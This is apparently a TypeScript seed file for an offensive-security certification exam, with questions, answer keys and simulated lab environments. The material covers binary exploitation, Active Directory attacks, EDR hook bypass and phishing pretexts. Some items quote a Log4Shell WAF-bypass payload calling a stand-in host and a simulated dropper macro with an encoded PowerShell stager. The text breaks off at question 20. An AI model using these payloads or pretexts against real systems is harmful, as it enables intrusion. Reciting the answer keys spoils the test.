import type { ExamSeed } from "./types";

/**
 * RED-501 — Elite Master Operator Capstone Exam.
 * 100 questions: 64 MCQ + 12 multi-select + 14 hands-on scenarios + 10 in-console
 * practical labs = 1,340 points. Full-kill-chain mastery: advanced exploitation,
 * AD forest compromise, cloud attack paths, evasion under EDR, detection
 * engineering, engagement command, and reporting/debrief.
 */
export const EXAM_RED501: ExamSeed = {
  slug: "red-501",
  name: "Elite Master Operator Capstone Exam",
  cert: "RED Certified Elite Master Operator",
  level: "insane",
  brief:
    "The RED-501 capstone is the hardest exam on the platform: a full simulated enterprise engagement that demands mastery of the entire kill chain — advanced exploitation, AD forest compromise, cloud attack paths, EDR evasion and detection engineering, post-exploitation, C2 infrastructure, engagement command and debrief. It mixes knowledge questions, hands-on artifact-analysis scenarios and in-console practical labs spread across ten multi-host environments. Pass at 70% within 240 minutes to earn the Elite Master Operator certification.",
  durationMin: 240,
  passPct: 70,
  xp: 2000,
  questions: [
    // ---- Q1 kill chain vs ATT&CK ----
    {
      idx: 1,
      type: "mcq",
      domain: "Full Kill Chain Execution",
      points: 10,
      prompt:
        "During the closeout debrief, the client CISO asks how Lockheed Martin's Cyber Kill Chain and MITRE ATT&CK Enterprise relate, because her board keeps conflating them. Which statement is accurate?",
      options: [
        "They are competing taxonomies — a mature program must formally adopt one and retire the other.",
        "The kill chain is an ordered phase model of a single intrusion (recon → actions on objectives), while ATT&CK is a granular, evidence-based matrix of observed tactics and techniques, each mapped to data sources so coverage can be measured.",
        "ATT&CK superseded the kill chain in 2015 and the kill chain is now deprecated terminology.",
        "The kill chain models post-compromise behavior only, and ATT&CK models pre-compromise behavior only.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "The kill chain (2009) gives an intrusion its macro-structure: seven sequential phases an adversary must complete. ATT&CK (2013+) exploded the middle of that chain into a technique matrix with data sources and detections per cell, making coverage a measurable engineering question. They are complementary models used by both red and blue teams — not competitors, and neither covers only one half of the intrusion.",
      },
    },
    // ---- Q2 ret2libc from checksec ----
    {
      idx: 2,
      type: "mcq",
      domain: "Advanced Exploitation",
      points: 10,
      prompt:
        "You control the length and content of input to a stack-overflow bug in a 32-bit lab binary. checksec reports:\n\n    Arch:  i386-32-little\n    RELRO: Partial RELRO\n    Stack: No canary found\n    NX:    NX enabled\n    PIE:   No PIE (0x8048000)\n\nWhich strategy is the correct next move?",
      options: [
        "Place shellcode at the start of the buffer and return into it — NX does not apply to the stack on 32-bit Linux.",
        "ret2libc: overwrite saved EIP with a `ret` alignment gadget, then system(), a junk return slot, and a pointer to a \"/bin/sh\" string — addresses resolved from a leaked libc pointer plus the static binary base.",
        "A format-string %n overwrite of the GOT — every 32-bit binary with a stack overflow also has a format-string bug.",
        "Heap spraying the .bss with a NOP sled and jumping there via a partial-overwrite brute force.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "NX is enforced on 32-bit Linux, so injected stack shellcode will not execute — you must reuse existing code. With no PIE the binary's PLT/GOT and gadgets are at fixed addresses, and with no canary the saved EIP is directly reachable; the classic chain is ret (for alignment) → system() → fake return → \"/bin/sh\". ASLR still randomizes libc, so a leak (e.g., puts@plt of a GOT entry) precedes the call. Format strings are a separate bug class, not a free consequence of a stack overflow.",
      },
    },
    // ---- Q3 kill chain ↔ ATT&CK mapping ----
    {
      idx: 3,
      type: "multi",
      domain: "Full Kill Chain Execution",
      points: 10,
      prompt:
        "You are building the engagement's reporting taxonomy. Which THREE statements correctly map the classic intrusion kill chain onto MITRE ATT&CK Enterprise?",
      options: [
        "The kill chain and ATT&CK use identical phase names, so mapping is a 1:1 rename.",
        "Delivery corresponds most closely to ATT&CK's Initial Access tactic.",
        "ATT&CK deprecates the kill chain, so mature programs should retire it from documentation.",
        "ATT&CK models much of what the kill chain calls Weaponization under the Resource Development tactic (acquiring infrastructure, capabilities, certificates).",
        "ATT&CK decomposes the post-compromise middle of the chain (Credential Access through Impact) far more granularly than the kill chain's single Actions-on-Objectives phase.",
      ],
      answer: {
        type: "multi",
        idxs: [1, 3, 4],
        explain:
          "Delivery ≈ Initial Access, Weaponization largely ≈ Resource Development, and the long middle of the intrusion is where ATT&CK earns its keep with per-technique granularity, data sources and detections. The phase names differ significantly (no 1:1 rename), and the models coexist happily — the kill chain for narrative structure, ATT&CK for engineering detail.",
      },
    },
    // ---- Q4 PMKID clientless ----
    {
      idx: 4,
      type: "mcq",
      domain: "Full Kill Chain Execution",
      points: 10,
      prompt:
        "On an on-site wireless assessment against SSID `CorpHQ` (WPA2-PSK), no client has associated for hours, so there is no 4-way handshake to capture. You have hcxdumptool and hcxpcapngtool. What does the PMKID attack actually give you?",
      options: [
        "A clientless capture: the AP's RSN PMKID from the first EAPOL frame, converted to a hashcat mode 22000 file and cracked offline against the PSK.",
        "A deauthentication flood that eventually forces the AP to disclose its passphrase in a WPS broadcast.",
        "The AP's WPS PIN, which you then brute-force with reaver.",
        "A precomputed PMK table valid for every SSID the company operates, because PMKs are not SSID-dependent.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Many APs include a PMKID (HMAC-SHA1 of the PMK with 'PMK Name' plus both MACs) in the very first EAPOL message when a client associates — so you can provoke one association yourself and capture it without any victim client. The resulting capture cracks offline with hashcat mode 22000. The PMK is salted with the SSID, so tables never transfer between SSIDs; WPS is an entirely separate attack surface.",
      },
    },
    // ---- Q5 PRACTICAL: phishing macro triage ----
    {
      idx: 5,
      type: "practical",
      domain: "Full Kill Chain Execution",
      points: 30,
      prompt: "PRACTICAL LAB — initial-access artifact triage on the forensic workstation.",
      practical: {
        brief:
          "Nordwind Logistics' mail gateway quarantined a spearphish aimed at accounts-payable, and the SOC shipped the drop to your forensic lane. You are the initial-access analyst on the capstone engagement: work the case statically, determine what the macro executes, and recover the dropper's campaign build tag — the first flag of the chain.",
        task:
          "Triage the case directory, run the static analysis the SOP prescribes, and recover the campaign build tag embedded in the macro body.",
        format: "rtd{snake_case_words}",
        env: {
          host: "ws-fin-07",
          user: "j.harper",
          os: "windows",
          motd: "Nordwind forensics lane — case workstation (simulated)",
          files: {
            "/home/j.harper/inbox/Invoice_Q3.eml":
              "From: Billing <billing@nordwind-logistics.example>\n" +
              "To: accounts-payable@nordwind.example\n" +
              "Subject: OVERDUE - Invoice Q3 remittance required today\n" +
              "Attachment: Invoice_Q3.docm (macros required for 'dynamic currency view')\n" +
              "\n" +
              "Mila,\n" +
              "The attached Q3 statement must be reconciled before the 17:00 wire cut-off.\n" +
              "Enable content when prompted so the currency view loads.\n" +
              "-- Nordwind Billing (authorized-assessment phish simulation)",
            "/home/j.harper/cases/case-2211/notes.md":
              "Case 2211 SOP - mail-borne samples:\n" +
              "1. NEVER detonate on this VM.\n" +
              "2. Static first:  olevba /home/j.harper/cases/case-2211/samples/Invoice_Q3.docm\n" +
              "3. Record the C2 endpoint and the campaign build tag from the macro body.\n" +
              "4. The build tag is the case flag; log it in rtd{...} format.",
            "/home/j.harper/cases/case-2211/samples/Invoice_Q3.docm":
              "OLE2 Compound Document (Word docm)\n" +
              "streams: VBA/ThisDocument, VBA/Module1\n" +
              "macros: ENABLED (AutoExec trigger present)\n" +
              "sha256: 4f7a1c...(truncated for case file)",
            "/home/j.harper/cases/case-2211/quarantine.log":
              "[2025-06-10 08:41:02] EDR: file quarantined C:\\Users\\mila\\Downloads\\Invoice_Q3.docm\n" +
              "[2025-06-10 08:41:02] reason: VBA macro with AutoExec trigger (suspicious)\n" +
              "[2025-06-10 08:41:03] sample preserved for forensics: case-2211\n" +
              "[2025-06-10 08:41:05] campaign tag: not resolved at the perimeter - analyst to extract",
            "/home/j.harper/.bash_history":
              "ls ~/cases/case-2211\n" +
              "cat cases/case-2211/notes.md\n" +
              "olevba cases/case-2211/samples/Invoice_Q3.docm | less\n" +
              "# TODO: finish the triage before the standup",
          },
          commands: {
            olevba:
              "olevba 0.60.1 on Python 3.11\n" +
              "\n" +
              "===============================================================================\n" +
              "FILE: Invoice_Q3.docm\n" +
              "Type: OLE\n" +
              "-------------------------------------------------------------------------------\n" +
              "VBA MACRO ThisDocument\n" +
              "in file: None - OLE stream: 'VBA/ThisDocument'\n" +
              "-------------------------------------------------------------------------------\n" +
              "Sub AutoOpen()\n" +
              "    Dim cmd As String, c2 As String\n" +
              "    cmd = \"cmd.exe /c powershell -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAbQBQAHIAaQB0AGUA...\"\n" +
              "    c2 = \"hxxp://cdn-check.nordwind-drop[.]test/stage2.js\"\n" +
              "    ' builder campaign tag: rtd{macro_autorun_dropper}\n" +
              "    Shell cmd, vbHide\n" +
              "End Sub\n" +
              "\n" +
              "-------------------------------------------------------------------------------\n" +
              "ANALYSIS:\n" +
              "+----------+----------+----------------------------------------+\n" +
              "| Type     | Keyword  | Description                            |\n" +
              "+----------+----------+----------------------------------------+\n" +
              "| AutoExec | AutoOpen | Runs when the Word document is opened  |\n" +
              "| Suspicious| Shell   | May run an executable or system command |\n" +
              "| Suspicious| Base64* | Base64-encoded string (possible payload) |\n" +
              "| IOC      | URL     | hxxp://cdn-check.nordwind-drop[.]test  |\n" +
              "+----------+----------+----------------------------------------+",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{macro_autorun_dropper}"],
        explain:
          "The SOP forbids detonation, so the path is pure static triage: the notes file gives the exact olevba invocation, and running it dumps the VBA stream. AutoOpen marks the macro as AutoExec (it fires on document open), Shell launches a hidden powershell -enc stager, and the builder's campaign tag sits in a comment in the macro body — exactly the kind of artifact real dropper builders leave behind.",
      },
    },
    // ---- Q6 badge cloning / OSDP ----
    {
      idx: 6,
      type: "mcq",
      domain: "Full Kill Chain Execution",
      points: 10,
      prompt:
        "During physical initial-access testing at a hospital client, you clone a 125 kHz proximity badge with a Proxmark and walk every perimeter door. The client's remediation budget covers ONE change to the access-control stack. Which one actually closes the cloning gap?",
      options: [
        "Quarterly rotation of card numbers in the access-control database.",
        "Migrating the reader/card infrastructure to OSDP over Secure Channel (or smart cards with per-transaction challenge-response), so each presentation is cryptographically authenticated and non-replayable.",
        "Encrypting the badge database at rest on the access-control server.",
        "Increasing reader transmit power so legitimate badges are read from farther away.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Legacy 125 kHz prox broadcasts a static facility code + card number with no nonce or authentication — anything the reader once heard can be replayed forever, which is exactly what your Proxmark does. OSDP with Secure Channel gives the channel mutual authentication, per-transaction freshness and line supervision (it even detects a cut or tapped reader line). Encrypting the server database protects data at rest, not the air interface; card-number rotation just changes which static value is replayed.",
      },
    },
    // ---- Q7 ROP chain composition ----
    {
      idx: 7,
      type: "multi",
      domain: "Advanced Exploitation",
      points: 10,
      prompt:
        "x86-64 target, NX enabled, stack overflow with full control of the saved return address, libc base known from an earlier leak. Which THREE components belong in a ret2libc chain that calls system(\"/bin/sh\")?",
      options: [
        "A `pop rdi; ret` gadget to load the first argument into RDI.",
        "A bare `ret` gadget to restore 16-byte stack alignment before entering system().",
        "The resolved address of system() and a pointer to the \"/bin/sh\" string inside the mapped libc.",
        "A NOP sled as wide as the overflow, to absorb address uncertainty before the first gadget.",
        "The current stack canary value, re-supplied at the head of the chain.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 1, 2],
        explain:
          "The chain is argument (pop rdi; ret), target (system) and data (/bin/sh), plus an alignment ret because misaligned stacks crash inside libc's SSE instructions (movaps). NOP sleds belong to injected-shellcode exploits and do nothing for fixed gadget addresses. The canary is validated at the function epilogue BEFORE the hijacked return executes, so it is a precondition of reaching RIP control (or a separate bypass problem), never a chain component.",
      },
    },
    // ---- Q8 tcache poisoning mechanics ----
    {
      idx: 8,
      type: "mcq",
      domain: "Advanced Exploitation",
      points: 10,
      prompt:
        "Target runs glibc 2.31. After a use-after-free on a 0x40-sized chunk you can overwrite the freed chunk's `fd` (tcache next) pointer with an arbitrary value. What does a correct poisoning write, and what is the result?",
      options: [
        "It writes the target address XOR (chunk_addr >> 12) — safe-linking is mandatory on glibc 2.31.",
        "It writes the raw target address: safe-linking only arrives in glibc 2.32, so the next same-size allocation returns the poisoned chunk and the one after returns your chosen address.",
        "Nothing — tcache poisoning was fully mitigated the moment tcache shipped in glibc 2.26.",
        "It writes the address of __free_hook only, because the tcache bin restricts which targets validate.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "On 2.31 the tcache singly-linked list stores raw pointers, so overwriting `fd` redirects the second allocation of that size to an arbitrary address (the first allocation consumes the chunk you poisoned, the second follows your pointer). Safe-linking — fd XOR (chunk address >> 12) — landed in glibc 2.32 and turned this into a leak-oracle problem. __free_hook was a popular target but never a validator-enforced one, and the hooks themselves were removed in glibc 2.34.",
      },
    },
    // ---- Q9 SCENARIO: lateral movement from auth log ----
    {
      idx: 9,
      type: "scenario",
      domain: "Full Kill Chain Execution",
      points: 20,
      prompt: "HANDS-ON — Reconstruct the lateral-movement technique from the log excerpt.",
      scenario: {
        brief:
          "You are reviewing the client's Security event log from the engagement window to write the attack timeline. The excerpt below covers 90 seconds on FILESRV-01 (10.20.5.23) and shows a single burst of activity that originated from WKSTN-22 (10.20.8.22). Identify the technique the operator used.",
        artifacts: [
          {
            name: "FILESRV-01 security log (excerpt)",
            body:
              "02:14:09  EventID 4624  An account was successfully logged on\n" +
              "          Logon Type: 3  Authentication Package: NTLM\n" +
              "          Source Network Address: 10.20.8.22  Workstation: WKSTN-22\n" +
              "          Target: CORP\\svc_sql\n" +
              "02:14:10  EventID 4648  A logon was attempted using explicit credentials\n" +
              "          Process: C:\\Windows\\System32\\WmiPrvSE.exe\n" +
              "02:14:11  EventID 4688  A new process has been created\n" +
              "          New Process Name: C:\\Windows\\System32\\cmd.exe\n" +
              "          Creator Process: C:\\Windows\\System32\\wbem\\WmiPrvSE.exe\n" +
              "          CommandLine: cmd.exe /c whoami & hostname\n" +
              "02:14:12  EventID 4688  New Process: C:\\Windows\\System32\\cscript.exe\n" +
              "          CommandLine: cscript //nologo C:\\Windows\\Temp\\col.js\n" +
              "02:14:39  EventID 4634  An account was logged off (Logon Type: 3)",
          },
        ],
        task:
          "Name the remote-execution technique this burst represents — either the ATT&CK technique ID or the classic tool family name used for it.",
        format: "ATT&CK technique ID (TXXXX) or tool family name.",
      },
      answer: {
        type: "input",
        accepted: ["wmiexec", "T1047", "wmi lateral movement", "wmi"],
        explain:
          "The signature is WmiPrvSE.exe (the WMI provider host) as the creator of cmd.exe with a semi-interactive command pattern — remote execution over WMI (ATT&CK T1047), the wmiexec/Impacket-Wmiexec style pattern, authenticated with NTLM type 3 from the operator's foothold. Distinguishing it from PsExec matters for the timeline: PsExec leaves 7045 service installs and ADMIN$ share access, while WMI rides DCOM and looks far more like administrator behavior. Note the logon type 3 + NTLM: consistent with pass-the-hash/overpass-the-hash as the underlying credential use.",
      },
    },
    // ---- Q10 %hn double write ----
    {
      idx: 10,
      type: "mcq",
      domain: "Advanced Exploitation",
      points: 10,
      prompt:
        "You control the format string of a printf-family bug in a 32-bit binary and must place the 32-bit value 0xbfffbeef at 0x0804a024. Exploit write-ups use TWO `%hn` writes to adjacent half-words rather than one `%n`. Why?",
      options: [
        "Each %hn writes 16 bits, so two writes to consecutive addresses set the halves independently — you never have to print padding proportional to a 32-bit value.",
        "The %hn conversion bypasses ASLR by querying the loader's map.",
        "The %n conversion only works on read-only pages, while %hn works on .data.",
        "FORTIFY_SOURCE silently corrupts any %n write larger than 8 bits, so %hn is the only safe unit.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "%n stores the running byte count, so a single %n for 0xbfffbeef would require printing roughly 3.2 billion padding characters before the conversion. %hn truncates the count to 16 bits, letting you write 0xbeef and 0xbfff as two independent small counts at consecutive addresses — a few hundred to ~49k printed bytes each. Steering which stack slot supplies the pointer is done with positional specifiers (%N$hn) or `%.`-padding. ASLR is irrelevant to the write itself, and FORTIFY_SOURCE blocks %n wholesale when the format is writable — it does not resize writes.",
      },
    },
    // ---- Q11 pretext selection ----
    {
      idx: 11,
      type: "mcq",
      domain: "Full Kill Chain Execution",
      points: 10,
      prompt:
        "Your authorized social-engineering assessment targets Nordwind's finance team. You must choose ONE call script. Which is most likely to succeed against a trained but busy accountant?",
      options: [
        "An anonymous caller offering a gift card for completing a five-minute survey.",
        "A caller impersonating the internal IT service desk, referencing the target's real recent ticket number, asking them to 're-validate' the VPN profile within 15 minutes before the emergency patch window closes.",
        "A caller claiming to be a police detective demanding the target's password for an ongoing fraud case.",
        "A heavily technical caller reading RFC excerpts to prove the request is legitimate.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "The strongest pretexts combine a trusted authority, context consistent with the target's daily reality, and urgency that forecloses verification — the ticket number proves insider knowledge, the service desk is an authority accountants do not interrogate, and the 15-minute deadline makes 'walk over to IT and ask' feel impossible. Threats trigger suspicion and escalation, anonymity removes the authority lever entirely, and jargon-heavy scripts signal 'this person is not one of us'.",
      },
    },
    // ---- Q12 post-2.34 write target ----
    {
      idx: 12,
      type: "mcq",
      domain: "Advanced Exploitation",
      points: 10,
      prompt:
        "Heap exploitation target: glibc 2.35, Full RELRO, PIE, and you have a leak giving you libc's base plus ONE arbitrary write via tcache poisoning. No stack address is known. Which is the canonical modern code-execution target?",
      options: [
        "__free_hook — set it to system() and free() a chunk whose data starts with \"/bin/sh\".",
        "A FILE-stream structure (FSOP): corrupt _IO_2_1_stdout_ / _IO_list_all so a later stream operation (exit or a write) walks a forged vtable path such as the wide-character functions and diverts execution.",
        "The stack canary's guard value in TLS, so you can then smash a return address blindly.",
        "The tcache_perthread_struct itself, to gain unlimited allocation control.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "glibc 2.34 removed __malloc_hook/__free_hook, killing the classic one-write wins. FSOP survives: glibc validates vtables against the registered __libc_IO_vtables section, but the wide-vtable paths (House of Apple style, abusing _IO_wfile_overflow and friends) still route through function pointers you can aim. The tcache_perthread_struct trick upgrades your write primitive but is not execution by itself; the canary guard is in TLS, not writable in any useful known location without further leaks, and Full RELRO has already closed the GOT.",
      },
    },
    // ---- Q13 Kerberoasting truths ----
    {
      idx: 13,
      type: "multi",
      domain: "AD Forest Compromise",
      points: 10,
      prompt:
        "You are briefing the client's identity team about Kerberoasting exposure. Which THREE statements are accurate?",
      options: [
        "Any authenticated domain user can request a service ticket (TGS) for any SPN-bearing account, regardless of that account's group membership.",
        "Kerberoasting requires Domain Admin privileges, or at least the right to read the krbtgt account's key.",
        "The attack forges a Ticket Granting Ticket signed with the krbtgt key and presents it to the KDC.",
        "Cracking happens offline after collection, so the domain controller only ever logs the initial 4769 ticket requests — the cracking itself is invisible to the DC.",
        "Service accounts with long random passwords (or AES-only keys) are materially more resistant to the offline crack than legacy RC4-enabled accounts with stale passwords.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 3, 4],
        explain:
          "Kerberoast requests a normal TGS for an SPN and cracks the encrypted portion offline; any domain user can do it and the only domain-side trace is the 4769. RC4 (0x17) tickets crack orders of magnitude faster than AES on commodity GPUs, which is why the classic guidance is long random service-account passwords, AES, and gMSA. Forging TGTs with the krbtgt key is a golden ticket — a different attack with a different prerequisite.",
      },
    },
    // ---- Q14 PrintNightmare ----
    {
      idx: 14,
      type: "mcq",
      domain: "AD Forest Compromise",
      points: 10,
      prompt:
        "The client asks why their remediation for CVE-2021-34527 (PrintNightmare) is 'disable the Print Spooler service on domain controllers'. What is the actual mechanism being remediated?",
      options: [
        "The spooler runs as SYSTEM and loads printer drivers over RPC with inadequate path/signature validation — a low-privileged user can supply a driver DLL that the spooler executes as SYSTEM, locally or remotely.",
        "The spooler negotiates SMB signing down to LM, enabling credential relay from the DC.",
        "The spooler logs all print jobs with the caller's plaintext credentials in the .SPL files.",
        "The spooler exposes an unauthenticated MS-RPRN endpoint that relays NTLM to LDAP.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "PrintNightmare is a driver-loading abuse: RpcAddPrinterDriverEx lets a low-priv user point the SYSTEM spooler at a DLL of their choosing (including UNC paths), which the spooler then loads and executes — a local privesc that is remotely reachable wherever the spooler listens, and the spooler runs on DCs by default. Disabling it removes both the code-loading surface and the RPC listener. The MS-RPRN coercion/relay description is the PrinterBug class — a different bug in the same service, used to force authentication rather than load code.",
      },
    },
    // ---- Q15 PRACTICAL: DMZ pivot to file server ----
    {
      idx: 15,
      type: "practical",
      domain: "Advanced Exploitation",
      points: 30,
      prompt: "PRACTICAL LAB — pivot from the DMZ foothold into the internal backup lane.",
      practical: {
        brief:
          "You exploited a file-upload flaw on the client's DMZ web tier and now sit as www-data on the DMZ host. The internal segment is only reachable from here. Locate the pivot path onto the internal file server, follow the backup lane, and recover the deployment token staged for the DR pipeline.",
        task:
          "Enumerate the DMZ foothold, pivot to the internal file server over ssh, and recover the staged deployment token.",
        format: "rtd{snake_case_words}",
        env: {
          host: "dmz-web02",
          user: "www-data",
          os: "linux",
          motd: "Nordwind DMZ — web tier (engagement foothold)",
          files: {
            "/var/www/html/index.html":
              "<!doctype html>\n" +
              "<html><head><title>Nordwind DMZ node</title></head>\n" +
              "<body><!-- maintenance placeholder --></body></html>",
            "/var/www/backup/db.conf":
              "# application database\n" +
              "DB_HOST=10.20.4.15\n" +
              "DB_USER=webapp\n" +
              "DB_PASS=Summer2024!prod\n" +
              "\n" +
              "# nightly backups are pulled over ssh from the internal lane\n" +
              "# lane account: svc_xfer@fs-01.internal (authorized key: /var/www/.ssh/id_ed25519)",
            "/var/www/.ssh/id_ed25519":
              "-----BEGIN OPENSSH PRIVATE KEY-----\n" +
              "b3BlbnNzaC1rZXktdjEAAAAAB3NzaC1lZDI1NTE5AAAAIP0f2k9Q... (key material)\n" +
              "-----END OPENSSH PRIVATE KEY-----",
            "/var/www/.ssh/known_hosts":
              "|1|c2f9a1b7e3d4...=|a41b08c9...= ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHQ... fs-01.internal",
            "/home/www-data/.bash_history":
              "cat /var/www/backup/db.conf\n" +
              "ssh svc_xfer@fs-01.internal\n" +
              "ls /srv/backups",
          },
          systems: [
            {
              host: "fs-01.internal",
              user: "svc_xfer",
              os: "linux",
              motd: "Nordwind internal file server — backup lane (simulated)",
              files: {
                "/srv/backups/README.txt":
                  "backup lane layout:\n" +
                  "- nightly.sh stages deployment bundles in /srv/backups/staging before the DR copy\n" +
                  "- staged bundles are signed; the deployment token travels with the bundle",
                "/srv/backups/nightly.sh":
                  "#!/bin/bash\n" +
                  "set -euo pipefail\n" +
                  "STAGE=/srv/backups/staging\n" +
                  "TOKEN=$STAGE/.deploy_token\n" +
                  "if [ ! -f \"$TOKEN\" ]; then echo 'missing deploy token' >&2; exit 1; fi\n" +
                  "tar -czf $STAGE/bundle_$(date +%F).tar.gz /etc/nordwind\n" +
                  "# token is consumed by the DR pipeline after the upload\n" +
                  "echo \"staged with token $(basename $TOKEN)\"",
                "/srv/backups/staging/manifest.md":
                  "staging contents:\n" +
                  "bundle_2025-06-11.tar.gz — sha256 OK\n" +
                  ".deploy_token — DR pipeline token (do not commit to the repo)",
                "/srv/backups/staging/.deploy_token": "rtd{ssh_pivot_file_server}",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{ssh_pivot_file_server}"],
        explain:
          "The foothold enumeration finds the app config, which names the backup lane account, the key that authorizes it and the target host; known_hosts confirms the route. After ssh'ing to fs-01.internal, the README and nightly.sh reveal that the DR pipeline is gated on a token file in the staging directory — reading the hidden .deploy_token completes the pivot objective. This is the standard DMZ-to-internal pattern: application configs leak infrastructure trust relationships faster than any scan.",
      },
    },
    // ---- Q16 addrof/fakeobj ----
    {
      idx: 16,
      type: "mcq",
      domain: "Advanced Exploitation",
      points: 10,
      prompt:
        "You triggered a type confusion in a JIT'd JavaScript engine and researchers describe the bug as 'addrof/fakeobj ready'. What do these two primitives jointly provide?",
      options: [
        "Arbitrary read/write: addrof leaks the heap address of a chosen object, and fakeobj wraps attacker-controlled data as an object reference — together they let you forge a typed array whose backing-store pointer you control.",
        "A sandbox escape — the engine's sandbox policies are disabled once both primitives exist.",
        "Only the ability to leak addresses; reading or writing still requires a separate renderer compromise.",
        "Direct control-flow hijacking by renaming JIT code pages through the garbage collector's name table.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "addrof turns an object reference into an integer address; fakeobj turns an integer into a reference the engine treats as real. The canonical composition forges a JSArray/JSTypedArray whose elements pointer and length you supply — arbitrary read/write in the renderer. Everything after that (WebAssembly RWX pages, JIT spraying to get shellcode, corrupting WASM instance data) is converting that R/W into execution; the sandbox escape is yet another stage beyond that.",
      },
    },
    // ---- Q17 userland hook bypasses ----
    {
      idx: 17,
      type: "multi",
      domain: "Evasion Under EDR",
      points: 10,
      prompt:
        "Your loader must survive an EDR that hooks sensitive ntdll exports in userland. Which THREE statements about defeating userland hooks are true?",
      options: [
        "Unhooking ntdll also disables the EDR's ETW providers and kernel callbacks.",
        "Direct syscalls execute the syscall instruction from your own stub, bypassing the hooked ntdll exports entirely.",
        "Mapping a known-good ntdll.dll from disk and copying its .text section over the hooked copy restores original syscall behavior.",
        "The kernel reapplies userland hooks every few seconds, so unhooking is futile.",
        "Indirect syscalls execute the syscall instruction inside the real ntdll, leaving a return address that stack-walking detections expect to see.",
      ],
      answer: {
        type: "multi",
        idxs: [1, 2, 4],
        explain:
          "Hooked exports live in ntdll's per-process .text — you can skip them (direct syscalls), repair them (fresh-copy unhooking), or pass through them plausibly (indirect syscalls, where the syscall;ret executes at its genuine ntdll address so unbacked-memory return addresses never appear). None of these touch kernel telemetry: ETW providers registered by the sensor and kernel callbacks still observe the operations, which is why mature evasion stacks combine userland bypasses with behavior discipline. Hooks are not re-applied by the kernel — re-hooking, when it happens, is a userland component doing it.",
      },
    },
    // ---- Q18 Log4Shell nested lookup ----
    {
      idx: 18,
      type: "mcq",
      domain: "Advanced Exploitation",
      points: 10,
      prompt:
        "The client's WAF blocked your Log4Shell (CVE-2021-44228) payload `${jndi:ldap://x.oast.test/a}` with a rule matching the literal string \"${jndi:\". Your second attempt `${${lower:j}ndi:ldap://x.oast.test/a}` reaches the application and triggers an outbound LDAP connection. Why did the second payload work?",
      options: [
        "Log4j evaluates lookups recursively at message-format time: ${lower:j} resolves to \"j\" after the WAF has already passed the request, and the resulting ${jndi:...} string is then evaluated in a later resolution pass.",
        "The `lower:` prefix tells the JVM to fall back to unencrypted LDAP, which the WAF does not inspect.",
        "The WAF rule was case-sensitive and the payload simply used lowercase j.",
        "Log4j only parses lookups when the logger is at DEBUG level, and your second request raised the level.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Log4j 2's message pattern resolver supports nested lookups and keeps resolving the result until no substitution remains. The payload that crosses the WAF never contains the literal \"${jndi:\" — the inner jndi lookup only assembles inside the formatter, after inspection. This is why blocklists for Log4Shell chased an endless tail of lookups (${lower:}, ${upper:}, ${env:}, Unicode, etc.) and the real fix was upgrading log4j-core past 2.17.1 / disabling message lookups.",
      },
    },
    // ---- Q19 SCENARIO: off-by-one null byte ----
    {
      idx: 19,
      type: "scenario",
      domain: "Advanced Exploitation",
      points: 20,
      prompt: "HANDS-ON — Analyze the frame layout and the one-byte overflow.",
      scenario: {
        brief:
          "You are auditing a 64-bit helper binary compiled with -fno-stack-protector (no canary, no PIE). The vulnerable routine is reconstructed below. When the caller passes exactly 64 characters, `dst[strlen(dst)] = 0` writes a single NUL one byte past the buffer. Determine what that NUL corrupts and what it enables.",
        artifacts: [
          {
            name: "reconstructed frame (no canary)",
            body:
              "void save(const char *s) {\n" +
              "    char dst[64];                 // [rbp-0x40]\n" +
              "    strncpy(dst, s, sizeof(dst)); // caller-controlled, exactly 64 chars OK\n" +
              "    dst[strlen(dst)] = '\\0';      // NUL write at dst[64] when full\n" +
              "}\n" +
              "\n" +
              "frame layout:\n" +
              "  rbp-0x40 .. rbp-0x01 : dst[64]\n" +
              "  rbp+0x00 .. rbp+0x07 : saved RBP\n" +
              "  rbp+0x08 .. rbp+0x0f : saved return address\n" +
              "  epilogue: leave; ret",
          },
        ],
        task: "Which structure does the stray NUL byte corrupt, and what does the classic exploitation of that corruption look like?",
        format: "Pick one option.",
      },
      options: [
        "The least-significant byte of the saved return address, enabling a partial RIP redirect into the buffer.",
        "The least-significant byte of the saved RBP — classic null-byte poisoning: the caller's leave;ret pivots RBP up to 0xf0 bytes into the same stack region, letting you land on a fake frame you planted in the buffer.",
        "The canary's terminating NUL byte, which is already 0x00, so nothing changes.",
        "Nothing — the NUL lands inside dst because strncpy always appends a terminator within bounds.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "dst occupies rbp-0x40..rbp-0x01, so dst[64] lands exactly on the saved RBP's low byte. Zeroing it shifts RBP down to the previous 0x100 boundary; when the caller's own leave;ret executes (mov rsp,rbp; pop rbp; ret), the stack pivots within the same page to a fake frame whose saved return address you control from buffer content. This is the textbook off-by-one null-byte attack — it never touches the return address of the vulnerable frame itself, which is why canaries (when present) are irrelevant to its mechanics here only because this build has none.",
      },
    },
    // ---- Q20 PassRole via Lambda ----
    {
      idx: 20,
      type: "mcq",
      domain: "Cloud Attack Paths",
      points: 10,
      prompt:
        "Cloud recon returns this inline policy attached to your compromised CI role in the target AWS account:\n\n{\n  \"Effect\": \"Allow\",\n  \"Action\": [\"iam:PassRole\", \"lambda:CreateFunction\", \"lambda:InvokeFunction\"],\n  \"Resource\": \"*\"\n}\n\nThe account also holds an `ops-admin` role with near-full privileges. What is the escalation?",
      options: [
        "PassRole grants sts:AssumeRole on ops-admin directly — call it and you are ops-admin.",
